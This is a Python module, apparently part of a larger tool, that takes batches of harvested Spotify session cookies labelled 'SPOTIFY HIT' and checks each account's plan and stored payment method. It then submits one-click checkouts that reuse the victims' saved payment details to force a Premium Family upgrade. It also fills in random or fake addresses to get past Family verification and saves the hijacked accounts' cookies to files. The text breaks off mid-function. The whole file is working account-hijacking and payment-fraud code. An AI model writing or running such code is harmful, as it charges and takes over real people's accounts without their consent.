#!/usr/bin/env python3
import os
import sys
import json
import re
import random
import uuid
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed

_HERE = os.path.dirname(os.path.abspath(__file__))
if _HERE not in sys.path:
    sys.path.insert(0, _HERE)

from core import *  # noqa: F401,F403

BLUE_BRIGHT = "\033[38;2;59;130;246m"
BG_BLUE     = "\033[48;2;37;99;235m\033[1;97m"
GRAY_BRIGHT = "\033[38;2;156;163;175m"
BG_GRAY     = "\033[48;2;107;114;128m\033[1;97m"

PURPLE_BRIGHT = "\033[38;2;168;85;247m"
BG_PURPLE     = "\033[48;2;147;112;219m\033[1;97m"
BG_YELLOW     = "\033[48;2;255;193;7m\033[30m\033[1m"
BG_GREEN      = "\033[48;2;30;215;96m\033[30m\033[1m"
BG_RED        = "\033[48;2;220;53;69m\033[1;97m"

DEFAULT_ADDRESS_BY_COUNTRY = {
    "US": {
        "recipientName": "Member Admin",
        "addressLine1": "742 Evergreen Terrace",
        "addressLine2": "",
        "city": "New York",
        "state": "NY",
        "postalCode": "10001",
        "country": "US",
    },
    "IN": {
        "recipientName": "Member Admin",
        "addressLine1": "12 MG Road",
        "addressLine2": "",
        "city": "Mumbai",
        "state": "MH",
        "postalCode": "400001",
        "country": "IN",
    },
    "BR": {
        "recipientName": "Member Admin",
        "addressLine1": "Av. Paulista 1000",
        "addressLine2": "",
        "city": "Sao Paulo",
        "state": "SP",
        "postalCode": "01310-100",
        "country": "BR",
    },
    "CA": {
        "recipientName": "Member Admin",
        "addressLine1": "100 Queen St W",
        "addressLine2": "",
        "city": "Toronto",
        "state": "ON",
        "postalCode": "M5H 2N2",
        "country": "CA",
    },
    "GB": {
        "recipientName": "Member Admin",
        "addressLine1": "221B Baker Street",
        "addressLine2": "",
        "city": "London",
        "state": "",
        "postalCode": "NW1 6XE",
        "country": "GB",
    },
    "FR": {
        "recipientName": "Member Admin",
        "addressLine1": "10 Rue de Rivoli",
        "addressLine2": "",
        "city": "Paris",
        "state": "",
        "postalCode": "75001",
        "country": "FR",
    },
    "ES": {
        "recipientName": "Member Admin",
        "addressLine1": "Calle de Alcala 45",
        "addressLine2": "",
        "city": "Madrid",
        "state": "",
        "postalCode": "28014",
        "country": "ES",
    },
    "PL": {
        "recipientName": "Member Admin",
        "addressLine1": "Marszalkowska 1",
        "addressLine2": "",
        "city": "Warsaw",
        "state": "",
        "postalCode": "00-001",
        "country": "PL",
    },
    "DE": {
        "recipientName": "Member Admin",
        "addressLine1": "Unter den Linden 1",
        "addressLine2": "",
        "city": "Berlin",
        "state": "",
        "postalCode": "10117",
        "country": "DE",
    },
    "AU": {
        "recipientName": "Member Admin",
        "addressLine1": "1 George Street",
        "addressLine2": "",
        "city": "Sydney",
        "state": "NSW",
        "postalCode": "2000",
        "country": "AU",
    },
    "IT": {
        "recipientName": "Member Admin",
        "addressLine1": "Via del Corso 100",
        "addressLine2": "",
        "city": "Roma",
        "state": "RM",
        "postalCode": "00186",
        "country": "IT",
    },
    "ZA": {
        "recipientName": "Member Admin",
        "addressLine1": "10 Adderley Street",
        "addressLine2": "",
        "city": "Cape Town",
        "state": "WC",
        "postalCode": "8001",
        "country": "ZA",
    },
    "NL": {
        "recipientName": "Member Admin",
        "addressLine1": "Damrak 1",
        "addressLine2": "",
        "city": "Amsterdam",
        "state": "",
        "postalCode": "1012 LG",
        "country": "NL",
    },
    "SE": {
        "recipientName": "Member Admin",
        "addressLine1": "Drottninggatan 1",
        "addressLine2": "",
        "city": "Stockholm",
        "state": "",
        "postalCode": "111 51",
        "country": "SE",
    },
    "MX": {
        "recipientName": "Member Admin",
        "addressLine1": "Av. Paseo de la Reforma 100",
        "addressLine2": "",
        "city": "Ciudad de Mexico",
        "state": "CDMX",
        "postalCode": "06600",
        "country": "MX",
    },
    "CO": {
        "recipientName": "Member Admin",
        "addressLine1": "Carrera 7 # 32-16",
        "addressLine2": "",
        "city": "Bogota",
        "state": "",
        "postalCode": "110311",
        "country": "CO",
    },
}


def resolve_individuals_file(target_path: str = None, results_dir: str = RESULTS_DIR) -> str | None:
    if os.path.isfile(INDIVIDUAL_FILE):
        return INDIVIDUAL_FILE
    return None


def _extract_saved_address(data: dict) -> dict | None:
    found = []

    def _walk(node):
        if isinstance(node, dict):
            keys_lower = {str(k).lower(): v for k, v in node.items()}
            has_street = any(
                k in keys_lower and keys_lower[k]
                for k in ("addressline1", "street", "streetaddress", "line1", "address_line_1")
            )
            has_city_or_zip = any(
                k in keys_lower and keys_lower[k]
                for k in ("city", "postalcode", "zip", "zipcode", "state", "region")
            )
            if has_street and has_city_or_zip:
                found.append(node)
            for v in node.values():
                _walk(v)
        elif isinstance(node, list):
            for item in node:
                _walk(item)

    _walk(data)
    return found[0] if found else None


def _find_family_offer_uri(page_props: dict) -> tuple[str | None, str]:
    tabs = (
        ((page_props or {}).get("subscriptionView") or {})
        .get("layout", {})
        .get("value", {})
        .get("tabs", [])
    ) or []
    for tab in tabs:
        for section in (tab.get("sections") or []):
            for comp in (section.get("components") or []):
                val = ((comp.get("component") or {}).get("value") or {})
                title = str(val.get("title", ""))
                if any(k in title.lower() for k in FAMILY_KEYWORDS):
                    if val.get("isActive"):
                        return None, "Already on Premium Family"
                    uri = (
                        (((val.get("primaryCta") or {}).get("action") or {}).get("action") or {})
                        .get("value", {})
                        .get("uri")
                    )
                    pricing_val = (((val.get("pricing") or {}).get("layout") or {}).get("value") or {})
                    price_str = " / ".join(
                        v
                        for v in (
                            pricing_val.get("firstRow"),
                            pricing_val.get("secondRow"),
                            pricing_val.get("title"),
                            pricing_val.get("body"),
                        )
                        if v
                    )
                    return uri, price_str or "Offer available"

    return None, "No Family transition offer"


def _locale_prefix_from_url(url_str: str) -> str:
    try:
        parts = [p for p in urlparse(url_str).path.split("/") if p]
        if parts and re.fullmatch(r"[a-z]{2}(?:-[a-z]{2})?", parts[0].lower()):
            return f"/{parts[0]}"
    except Exception:
        pass
    return ""


def print_upgrade_card(res: dict, total: int):
    """Renders a card box with GRAY for Free plan, BLUE for Premium plan, and status badges."""
    st = res.get("status", "SKIPPED")
    plan_txt = str(res.get("current_plan", "")).lower()

    if st == "DEAD":
        border_col = RED_BRIGHT
        badge = f"{BG_RED} DEAD {RESET}"
        raw_badge = " DEAD "
    elif st == "UPGRADE":
        border_col = PURPLE_BRIGHT
        badge = f"{BG_PURPLE} UPGRADE {RESET}"
        raw_badge = " UPGRADE "
    elif st == "MANAGER":
        border_col = GREEN_BRIGHT
        badge = f"{BG_GREEN} MANAGER {RESET}"
        raw_badge = " MANAGER "
    elif "free" in plan_txt:
        border_col = GRAY_BRIGHT
        badge = f"{BG_GRAY} FREE {RESET}"
        raw_badge = " FREE "
    elif any(k in plan_txt for k in ("premium", "duo", "family", "student", "individual")):
        border_col = BLUE_BRIGHT
        badge = f"{BG_BLUE} PREMIUM {RESET}"
        raw_badge = " PREMIUM "
    else:
        border_col = YELLOW_BR
        badge = f"{BG_YELLOW} SKIPPED {RESET}"
        raw_badge = " SKIPPED "

    term_w = get_terminal_width()
    box_w = min(96, term_w - 2) if term_w >= 92 else max(78, term_w)
    margin = " " * max(0, (term_w - box_w) // 2)
    inner_w = box_w - 4

    title = f"[{res['index']}/{total}] {res['email']}"
    max_title_len = max(10, inner_w - len(raw_badge) - 1)
    title_clean = title[:max_title_len]
    pad_title = max(0, inner_w - len(title_clean) - len(raw_badge))

    print(f"{margin}{border_col}╔{'═' * (box_w - 2)}╗{RESET}")
    print(f"{margin}{border_col}║ {RESET}{WHITE_BOLD}{title_clean}{RESET}{' ' * pad_title}{badge}{border_col} ║{RESET}")
    print(f"{margin}{border_col}╠{'═' * (box_w - 2)}╣{RESET}")

    label_w = 12
    val_w = max(10, inner_w - (2 + label_w + 2))
    for label, val in res.get("lines", []):
        val_str = str(val) if val is not None else ""
        chunks = [val_str[i:i + val_w] for i in range(0, max(1, len(val_str)), val_w)]
        for i, chunk in enumerate(chunks):
            pref = f"  {label:<{label_w}}: " if i == 0 else f"  {'':<{label_w}}  "
            pad = " " * max(0, val_w - len(chunk))
            print(f"{margin}{border_col}║ {RESET}{pref}{WHITE_BOLD}{chunk}{RESET}{pad}{border_col} ║{RESET}")

    print(f"{margin}{border_col}╚{'═' * (box_w - 2)}╝{RESET}\n")


def _mup_post(session: requests.Session, path: str, payload: dict, headers: dict):
    """Posts to Spotify MUP addresses API with automatic x-csrf-token rotation and 401 retry."""
    url = f"https://www.spotify.com/api/mup/addresses/v1/{path.lstrip('/')}"
    resp = session.post(url, json=payload, headers=headers, timeout=REQUEST_TIMEOUT)
    if resp.headers.get("x-csrf-token"):
        headers["x-csrf-token"] = resp.headers["x-csrf-token"]
    if resp.status_code == 401 and headers.get("x-csrf-token"):
        resp = session.post(url, json=payload, headers=headers, timeout=REQUEST_TIMEOUT)
        if resp.headers.get("x-csrf-token"):
            headers["x-csrf-token"] = resp.headers["x-csrf-token"]
    return resp


def ensure_family_address(
    session: requests.Session,
    locale_prefix: str = "",
    country_code: str = "US",
    dry_run: bool = False,
) -> tuple[bool, str]:
    cc = (country_code or "").strip().upper()
    if len(cc) != 2:
        try:
            r_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=8)
            if r_prof.status_code == 200:
                prof_cc = (r_prof.json().get("profile") or {}).get("country")
                if prof_cc and len(str(prof_cc).strip()) == 2:
                    cc = str(prof_cc).strip().upper()
        except Exception:
            pass
    if len(cc) != 2 and locale_prefix:
        slug = locale_prefix.strip("/").split("-")[0].upper()
        if len(slug) == 2:
            cc = slug
    if not cc or len(cc) != 2:
        cc = "US"

    try:
        csrf_token = None
        home_id = ""
        referer_url = f"https://www.spotify.com{locale_prefix}/family/home-hub/"

        # 1. Check Family Home Hub (and setup page if needed) for saved address, homeId & csrfToken
        for hub_url in (
            f"https://www.spotify.com{locale_prefix}/family/home-hub/",
            "https://www.spotify.com/family/home-hub/",
            f"https://www.spotify.com{locale_prefix}/family/setup/",
            "https://www.spotify.com/family/setup/",
        ):
            try:
                r_hub = session.get(hub_url, allow_redirects=True, timeout=REQUEST_TIMEOUT)
                if "login" in r_hub.url:
                    return False, "Session expired during address check"
                referer_url = r_hub.url
                hub_nd = extract_next_data_from_html(r_hub.text)
                if hub_nd:
                    csrf_token = (hub_nd.get("props") or {}).get("csrfToken") or csrf_token
                    hub_props = (hub_nd.get("props") or {}).get("pageProps") or {}
                    hub_data = hub_props.get("homeHubData") or {}
                    hub_addr = hub_data.get("address")
                    if isinstance(hub_addr, str) and hub_addr.strip():
                        return True, f"Already set ({hub_addr.strip()})"
                    if isinstance(hub_addr, dict):
                        line1 = hub_addr.get("addressLine1") or hub_addr.get("street") or hub_addr.get("line1")
                        if line1:
                            return True, f"Already set ({line1})"
                    home_id = hub_data.get("homeId") or home_id
                    if home_id and csrf_token:
                        break
            except Exception:
                continue

        if dry_run:
            return True, f"[DRY RUN] Would pick & save random address for {cc}"

        last_err = "Not set"
        session_token = str(uuid.uuid4())
        post_headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Origin": "https://www.spotify.com",
            "Referer": referer_url,
        }
        if csrf_token:
            post_headers["x-csrf-token"] = csrf_token

        # 2. Pick a random verified address in the account's country via MUP autocomplete -> confirm -> save
        if home_id:
            queries = ["10", "12", "25", "100", "Main", "Av", "Calle", "Rue"]
            random.shuffle(queries)
            candidates = []
            for q in queries[:4]:
                try:
                    r_ac = _mup_post(
                        session,
                        "address/autocomplete/",
                        {"text": q, "country": cc, "sessionToken": session_token, "isOwner": True},
                        post_headers,
                    )
                    if r_ac.status_code == 200:
                        items = (r_ac.json() or {}).get("addresses") or []
                        valid = [
                            it for it in items
                            if isinstance(it.get("address"), dict) and it["address"].get("googlePlaceId")
                        ]
                        if valid:
                            candidates = valid
                            break
                    else:
                        last_err = f"Autocomplete HTTP {r_ac.status_code}"
                except Exception as e:
                    last_err = str(e)

            random.shuffle(candidates)
            for cand in candidates[:3]:
                addr_obj = cand["address"]
                place_id = addr_obj.get("googlePlaceId") or ""
                addr_text = addr_obj.get("address") or ""
                try:
                    r_conf = _mup_post(
                        session,
                        "user/confirm-user-address/",
                        {"address_google_place_id": place_id, "session_token": session_token, "is_owner": True},
                        post_headers,
                    )
                    if r_conf.status_code != 200:
                        last_err = f"Confirm HTTP {r_conf.status_code}"
                        continue
                    d_conf = r_conf.json() or {}
                    final_text = d_conf.get("addressText") or addr_text
                    final_place_id = d_conf.get("addressGooglePlaceId") or place_id
                    r_save = _mup_post(
                        session,
                        "user/address",
                        {
                            "plan_id": home_id,
                            "address": final_text,
                            "address_google_place_id": final_place_id,
                            "session_token": session_token,
                        },
                        post_headers,
                    )
                    if r_save.status_code in (200, 201, 204):
                        return True, f"Set random ({final_text})"
                    last_err = f"Save HTTP {r_save.status_code}"
                except Exception as e:
                    last_err = str(e)

        # 3. Fallback: confirm default country address without place_id -> save
        default_addr = DEFAULT_ADDRESS_BY_COUNTRY.get(
            cc,
            {
                "recipientName": "Member Admin",
                "addressLine1": "100 Main Street",
                "addressLine2": "",
                "city": "Metropolis",
                "state": "",
                "postalCode": "10001",
                "country": cc,
            },
        )
        full_addr_str = ", ".join(
            p for p in (
                default_addr.get("addressLine1"),
                default_addr.get("city"),
                " ".join(x for x in (default_addr.get("state"), default_addr.get("postalCode")) if x),
                cc,
            ) if p
        )
        if home_id:
            try:
                r_conf_fb = _mup_post(
                    session,
                    "user/confirm-user-address-without-place-id/",
                    {"address": full_addr_str, "is_owner": True},
                    post_headers,
                )
                if r_conf_fb.status_code == 200:
                    d_fb = r_conf_fb.json() or {}
                    r_save_fb = _mup_post(
                        session,
                        "user/address",
                        {
                            "plan_id": home_id,
                            "address": d_fb.get("addressText") or full_addr_str,
                            "address_google_place_id": d_fb.get("addressGooglePlaceId") or "",
                            "session_token": session_token,
                        },
                        post_headers,
                    )
                    if r_save_fb.status_code in (200, 201, 204):
                        return True, f"Set default ({d_fb.get('addressText') or full_addr_str})"
                    last_err = f"Save HTTP {r_save_fb.status_code}"
            except Exception as e:
                last_err = str(e)

        return False, f"Not set ({last_err})"
    except Exception as e:
        return False, f"Address check error: {e}"


def check_single_upgrade_account(idx: int, total: int, entry: dict, dry_run: bool = False) -> dict:
    cookies = entry["cookies"]
    raw_text = entry.get("raw", "")
    session = create_spotify_session(cookies)

    email = "Unknown"
    country = "Unknown"
    plan_hint = "Unknown"

    em = re.search(r"Email:\s*([^\r\n]+)", raw_text)
    if em:
        email = em.group(1).strip()
    cm = re.search(r"Country:\s*([^\r\n]+)", raw_text)
    if cm:
        country = cm.group(1).strip()
    pm = re.search(r"Plan:\s*([^\r\n]+)", raw_text)
    if pm:
        plan_hint = pm.group(1).strip()

    res = {
        "index": idx,
        "total": total,
        "session": session,
        "email": email,
        "country": country,
        "current_plan": plan_hint,
        "payment": "Unknown",
        "locale_prefix": "",
        "checkout_url": None,
        "session_id": None,
        "status": "SKIPPED",
        "reason": "",
        "lines": [],
        "raw": raw_text,
        "cookies": cookies,
    }

    try:
        r_ov = session.get("https://www.spotify.com/account/overview/", allow_redirects=True, timeout=REQUEST_TIMEOUT)
        if "login" in r_ov.url or r_ov.status_code in (401, 403):
            res["status"] = "DEAD"
            res["reason"] = f"Dead cookie / session expired (HTTP {r_ov.status_code})"
            res["lines"] = [
                ("Country", res["country"]),
                ("Plan", res["current_plan"]),
                ("Status", res["reason"]),
            ]
            return res

        locale_prefix = _locale_prefix_from_url(r_ov.url)
        res["locale_prefix"] = locale_prefix

        ov_props = (extract_next_data_from_html(r_ov.text).get("props") or {}).get("pageProps") or {}
        overview = ov_props.get("overview") or {}
        self_info = overview.get("self") or {}
        if self_info.get("email"):
            res["email"] = self_info["email"]
        if self_info.get("country"):
            res["country"] = str(self_info["country"]).upper()

        try:
            resp_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=8)
            if resp_prof.status_code == 200:
                pdata = resp_prof.json().get("profile") or {}
                if pdata.get("email"):
                    res["email"] = pdata["email"]
                if pdata.get("country"):
                    res["country"] = str(pdata["country"]).upper()
        except Exception:
            pass

        if res["country"] == "Unknown" and locale_prefix:
            res["country"] = locale_prefix.strip("/").split("-")[0].upper()

        subs = self_info.get("currentSubscriptions") or []
        cards = (ov_props.get("dynamicWidgets") or {}).get("PlanCard") or []
        card_props = (cards[0].get("props") or {}) if cards else {}

        if subs:
            sp = subs[0].get("subscriptionProduct") or {}
            res["current_plan"] = (
                (sp.get("marketingPlan") or {}).get("planNameLong")
                or sp.get("name")
                or res["current_plan"]
            )
        elif card_props.get("planName"):
            res["current_plan"] = card_props["planName"]

        pay = overview.get("paymentInfo") or {}
        if pay.get("title"):
            res["payment"] = f"{pay.get('title')} {pay.get('subtitle', '')} ({pay.get('paymentStatus', '')})".strip()
        elif card_props.get("subDescription"):
            res["payment"] = str(card_props["subDescription"]).strip()

        if any(k in res["current_plan"].lower() for k in FAMILY_KEYWORDS):
            addr_ok, addr_msg = ensure_family_address(
                session,
                locale_prefix=locale_prefix,
                country_code=res["country"],
                dry_run=dry_run,
            )
            addr_status = f"{addr_msg} [✓]" if addr_ok else f"{addr_msg} [!]"
            res["status"] = "MANAGER"
            res["reason"] = "Already on Premium Family"
            res["lines"] = [
                ("Country", res["country"]),
                ("Plan", res["current_plan"]),
                ("Payment", res["payment"]),
                ("State", "Already on Spotify Family"),
                ("Family Address", addr_status),
            ]
            return res

        r_chg = session.get(
            f"https://www.spotify.com{locale_prefix}/account/subscription/change/",
            allow_redirects=True,
            timeout=REQUEST_TIMEOUT,
        )
        chg_props = extract_next_data_from_html(r_chg.text).get("props", {}).get("pageProps", {})
        transition_uri, offer_note = _find_family_offer_uri(chg_props)

        if not transition_uri:
            res["status"] = "SKIPPED"
            res["reason"] = offer_note
            res["lines"] = [
                ("Country", res["country"]),
                ("Plan", res["current_plan"]),
                ("Payment", res["payment"]),
                ("State", res["reason"]),
            ]
            return res

        if transition_uri.startswith("http"):
            transition_url = transition_uri
        elif locale_prefix and not transition_uri.startswith(locale_prefix + "/"):
            transition_url = f"https://www.spotify.com{locale_prefix}{transition_uri}"
        else:
            transition_url = f"https://www.spotify.com{transition_uri}"
        r_chk = session.get(transition_url, allow_redirects=True, timeout=REQUEST_TIMEOUT)
        chk_props = ((extract_next_data_from_html(r_chk.text).get("props") or {}).get("pageProps") or {})
        session_id = chk_props.get("checkoutSessionId")
        if not session_id:
            res["status"] = "SKIPPED"
            res["reason"] = "No one-click checkoutSessionId"
            res["lines"] = [
                ("Country", res["country"]),
                ("Plan", res["current_plan"]),
                ("Payment", res["payment"]),
                ("State", res["reason"]),
            ]
            return res

        checkout_obj = (
            ((chk_props.get("unifiedCheckoutResponse") or {}).get("data") or {})
            .get("spotifyCheckout") or {}
        )
        variation = (checkout_obj.get("completeCheckoutSection") or {}).get("variation")
        if variation and variation != "completeCheckoutOneClick":
            res["status"] = "SKIPPED"
            res["reason"] = f"Variation '{variation}' skipped"
            res["lines"] = [
                ("Country", res["country"]),
                ("Plan", res["current_plan"]),
                ("Payment", res["payment"]),
                ("State", res["reason"]),
            ]
            return res

        res["checkout_url"] = r_chk.url
        res["session_id"] = session_id
        res["status"] = "UPGRADE"
        res["reason"] = offer_note
        res["lines"] = [
            ("Country", res["country"]),
            ("Plan", res["current_plan"]),
            ("Payment", res["payment"]),
            ("State", f"Can Upgrade ({offer_note})"),
        ]
        return res

    except Exception as e:
        res["status"] = "SKIPPED"
        res["reason"] = f"Skipped: {e}"
        res["lines"] = [
            ("Country", res["country"]),
            ("Plan", res["current_plan"]),
            ("State", res["reason"]),
        ]
        return res


def _save_upgraded_manager(item: dict, results_dir: str = RESULTS_DIR):
    """Appends a Family Manager account to results/manager.txt if not already present by sp_dc."""
    raw_text = item.get("raw", "")
    sp_dc = (item.get("cookies") or {}).get("sp_dc", "")
    if not raw_text:
        return
    mgr_file = os.path.join(results_dir, "manager.txt")
    with file_lock:
        if os.path.isfile(mgr_file) and sp_dc:
            try:
                existing = open(mgr_file, "r", encoding="utf-8", errors="ignore").read()
                if sp_dc in existing:
                    return
            except Exception:
                pass
        entry = (
            f"✅ SPOTIFY HIT\n"
            f"Email: {item.get('email', 'Unknown')}\n"
            f"Country: {item.get('country', 'Unknown')}\n"
            f"Plan: Premium Family\n"
            f"Role: Family Plan Manager (Admin)\n"
            f"{raw_text}\n"
            f"========================================\n\n"
        )
        with open(mgr_file, "a", encoding="utf-8") as f:
            f.write(entry)


def _save_new_manager_file(item: dict, results_dir: str = RESULTS_DIR):
    """Saves a newly upgraded Family Manager's cookies to results/new-manager/<email>.txt."""
    raw_text = item.get("raw", "")
    if not raw_text:
        return
    new_mgr_dir = os.path.join(results_dir, "new-manager")
    os.makedirs(new_mgr_dir, exist_ok=True)
    email = str(item.get("email") or f"manager_{item.get('index', 1)}")
    safe_name = re.sub(r"[^a-zA-Z0-9._@-]+", "_", email).strip("._") or f"manager_{item.get('index', 1)}"
    target_path = os.path.join(new_mgr_dir, f"{safe_name}.txt")
    with file_lock:
        if os.path.exists(target_path):
            target_path = os.path.join(new_mgr_dir, f"{safe_name}_{item.get('index', 1)}.txt")
        entry = (
            f"# Email: {item.get('email', 'Unknown')}\n"
            f"# Country: {item.get('country', 'Unknown')}\n"
            f"# Plan: Premium Family\n"
            f"# Role: Family Plan Manager (Admin)\n"
            f"{raw_text}\n"
        )
        with open(target_path, "w", encoding="utf-8") as f:
            f.write(entry)


def implant_single_upgrade(
    item: dict,
    dry_run: bool = False,
    results_dir: str = RESULTS_DIR,
    save_to_new_manager: bool = False,
) -> dict:
    session = item["session"]
    locale_prefix = item["locale_prefix"]
    country = item["country"]

    if dry_run:
        return {
            "index": item["index"],
            "total": item["total"],
            "email": item["email"],
            "status": "UPGRADE",
            "lines": [
                ("Country", country),
                ("Subscription", f"[DRY RUN] Session {item['session_id']}"),
                ("Family Address", "[DRY RUN] Would check/set address"),
            ],
        }

    try:
        r_sub = session.post(
            "https://payments.spotify.com/checkout/api/unified-checkout/submit-checkout-session/",
            json={
                "checkoutSessionId": item["session_id"],
                "submitAction": "SUBMIT_CHECKOUT_REUSE_DETAILS",
            },
            headers={
                "Content-Type": "application/json",
                "Accept": "application/json",
                "Origin": "https://payments.spotify.com",
                "Referer": item["checkout_url"],
            },
            timeout=REQUEST_TIMEOUT,
        )
        if r_sub.status_code != 200:
            return {
                "index": item["index"],
                "total": item["total"],
                "email": item["email"],
                "status": "SKIPPED",
                "lines": [
                    ("Country", country),
                    ("Subscription", f"Skipped (HTTP {r_sub.status_code})"),
                    ("Family Address", "Skipped"),
                ],
            }

        data = r_sub.json()
        success = data.get("data", {}).get("success") or {}
        success_url = success.get("successUrl", "")
        if not success_url:
            return {
                "index": item["index"],
                "total": item["total"],
                "email": item["email"],
                "status": "SKIPPED",
                "lines": [
                    ("Country", country),
                    ("Subscription", "Skipped by checkout response"),
                    ("Family Address", "Skipped"),
                ],
            }

        order_match = re.search(r"orderId=([^&]+)", success_url)
        order_id = order_match.group(1) if order_match else "confirmed"

        try:
            session.get(success_url, allow_redirects=True, timeout=REQUEST_TIMEOUT)
        except Exception:
            pass

        addr_ok, addr_msg = ensure_family_address(session, locale_prefix=locale_prefix, country_code=country)
        addr_status = f"{addr_msg} [✓]" if addr_ok else f"{addr_msg} [!]"
        if save_to_new_manager:
            _save_new_manager_file(item, results_dir=results_dir)
        else:
            _save_upgraded_manager(item, results_dir=results_dir)

        return {
            "index": item["index"],
            "total": item["total"],
            "email": item["email"],
            "status": "MANAGER",
            "account": {
                "cookies": item.get("cookies", {}),
                "raw": item.get("raw", ""),
                "email": item.get("email", "Unknown"),
            },
            "lines": [
                ("Country", country),
                ("Subscription", f"Premium Family (Order: {order_id}) [✓]"),
                ("Family Address", addr_status),
            ],
        }

    except Exception as e:
        return {
            "index": item["index"],
            "total": item["total"],
            "email": item["email"],
            "status": "SKIPPED",
            "lines": [
                ("Country", country),
                ("Subscription", f"Skipped ({e})"),
                ("Family Address", "Skipped"),
            ],
        }


def run_upgrade_accounts(
    target_path: str = None,
    dry_run: bool = False,
    auto_confirm: bool = True,
    interactive: bool = True,
    results_dir: str = RESULTS_DIR,
    progress_cb=None,
    log_cb=None,
    accounts_override: list = None,
    save_to_new_manager: bool = False,
):
    if interactive:
        clear_console()
        render_banner()
        print(center_line(f"{WHITE_BOLD}>>> RUNNING /upgrade: UPGRADE TO PREMIUM FAMILY{RESET}") + "\n")

    if accounts_override is not None:
        accounts = dedupe_accounts_by_sp_dc(accounts_override)
        source_label = "scanned Individual accounts"
    else:
        cookie_file = resolve_individuals_file(target_path, results_dir=results_dir)
        if not cookie_file:
            msg = "Could not find results/individual.txt!"
            if log_cb:
                log_cb(f"[!] {msg}")
            if interactive:
                print(center_line(f"{RED_BRIGHT}[!] {msg}{RESET}"))
                wait_for_enter()
            return {"total": 0, "done": 0, "skipped": 0, "upgraded_accounts": []}

        try:
            accounts = dedupe_accounts_by_sp_dc(parse_accounts_from_file(cookie_file))
            source_label = os.path.basename(cookie_file)
        except Exception as e:
            msg = f"Failed to parse {os.path.basename(cookie_file)}: {e}"
            if log_cb:
                log_cb(f"[!] {msg}")
            if interactive:
                print(center_line(f"{RED_BRIGHT}[!] {msg}{RESET}"))
                wait_for_enter()
            return {"total": 0, "done": 0, "skipped": 0, "upgraded_accounts": []}

    total = len(accounts)
    if total == 0:
        msg = f"No accounts found in {source_label}."
        if log_cb:
            log_cb(f"[!] {msg}")
        if interactive:
            print(center_line(f"{YELLOW_BR}[!] {msg}{RESET}"))
            wait_for_enter()
        return {"total": 0, "done": 0, "skipped": 0, "upgraded_accounts": []}

    if log_cb:
        log_cb(f"[*] Checking {total} account(s) to upgrade...")
    if interactive:
        print(center_line(f"{GREEN_BRIGHT}[*] Loaded {total} account(s) from {source_label}.{RESET}"))
        print(center_line(f"{GRAY}[*] Phase 1: Checking accounts with {NUM_THREADS} threads...{RESET}") + "\n")

    check_results = []
    phase1_done = 0
    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        futures = [
            executor.submit(check_single_upgrade_account, i, total, acc, dry_run)
            for i, acc in enumerate(accounts, 1)
        ]
        for fut in as_completed(futures):
            res = fut.result()
            if res["status"] == "MANAGER" and not dry_run and not save_to_new_manager:
                _save_upgraded_manager(res, results_dir=results_dir)
            check_results.append(res)
            phase1_done += 1
            if progress_cb:
                progress_cb(phase1_done, total * 2, f"Checking {phase1_done}/{total}")
            if log_cb:
                log_cb(f"[Check {phase1_done}/{total}] {res['email']} -> {res['status']}")
            if interactive:
                with print_lock:
                    print_upgrade_card(res, total)

    check_results.sort(key=lambda x: x["index"])
    upgrade_ready = [r for r in check_results if r["status"] == "UPGRADE"]
    manager_count = sum(1 for r in check_results if r["status"] == "MANAGER")
    skipped_count = sum(1 for r in check_results if r["status"] == "SKIPPED")
    dead_count = sum(1 for r in check_results if r["status"] == "DEAD")

    if interactive:
        print_summary_box(
            "UPGRADE CHECK SUMMARY",
            [
                f"  Total Checked   : {WHITE_BOLD}{total:<12}{RESET}",
                f"  Can Upgrade     : {PURPLE_BRIGHT}{len(upgrade_ready):<12}{RESET} (purple)",
                f"  Already Manager : {GREEN_BRIGHT}{manager_count:<12}{RESET} (green)",
                f"  Skipped         : {YELLOW_BR}{skipped_count:<12}{RESET} (yellow)",
                f"  Dead Cookies    : {RED_BRIGHT}{dead_count:<12}{RESET} (red)",
            ],
            border_color=PURPLE_BRIGHT,
        )

    if not upgrade_ready:
        if log_cb:
            log_cb(f"[*] Phase 1 complete: {manager_count} manager, {skipped_count} skipped, {dead_count} dead. No accounts ready to upgrade.")
        if progress_cb:
            progress_cb(1, 1, "Complete")
        if interactive:
            print(center_line(f"{YELLOW_BR}[*] No accounts ready for upgrade.{RESET}"))
            wait_for_enter()
        return {"total": total, "done": manager_count, "skipped": skipped_count, "upgraded_accounts": []}

    if not auto_confirm and not dry_run and interactive:
        choice = input(
            center_line(f"{WHITE_BOLD}Implant Premium Family + auto-address on {len(upgrade_ready)} account(s)? (y/n): {RESET}")
        ).strip().lower()
        if choice not in ("y", "yes"):
            print("\n" + center_line(f"{GRAY}[*] Operation cancelled. No upgrades implanted.{RESET}"))
            wait_for_enter()
            return {"total": total, "done": 0, "skipped": len(upgrade_ready)}
        print()

    mode_tag = " [DRY RUN]" if dry_run else ""
    if log_cb:
        log_cb(f"[+] {len(upgrade_ready)} account(s) will be successfully upgraded.")
        log_cb(f"[*] Starting upgrades{mode_tag}...")
    if interactive:
        print(center_line(f"{GRAY}[*] Phase 2: Implanting upgrades{mode_tag} with {NUM_THREADS} threads...{RESET}") + "\n")

    done_count = 0
    implanted_skipped = 0
    phase2_done = 0
    upgraded_accounts = []
    with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
        futures = [
            executor.submit(implant_single_upgrade, item, dry_run, results_dir, save_to_new_manager)
            for item in upgrade_ready
        ]
        for fut in as_completed(futures):
            out = fut.result()
            if out["status"] in ("MANAGER", "UPGRADE"):
                done_count += 1
                if out.get("account"):
                    upgraded_accounts.append(out["account"])
            else:
                implanted_skipped += 1
            phase2_done += 1
            if progress_cb:
                progress_cb(total + phase2_done, total + len(upgrade_ready), f"Upgrading {phase2_done}/{len(upgrade_ready)}")
            if log_cb:
                log_cb(f"[Upgrade {phase2_done}/{len(upgrade_ready)}] {out['email']} -> {out['status']}")
            if interactive:
                with print_lock:
                    print_upgrade_card(out, total)

    if log_cb:
        log_cb(f"[+] Upgrade complete: {done_count} upgraded, {implanted_skipped} skipped.")
    if interactive:
        print_summary_box(
            f"UPGRADE IMPLANT SUMMARY{mode_tag}",
            [
                f"  Attempted       : {WHITE_BOLD}{len(upgrade_ready):<12}{RESET}",
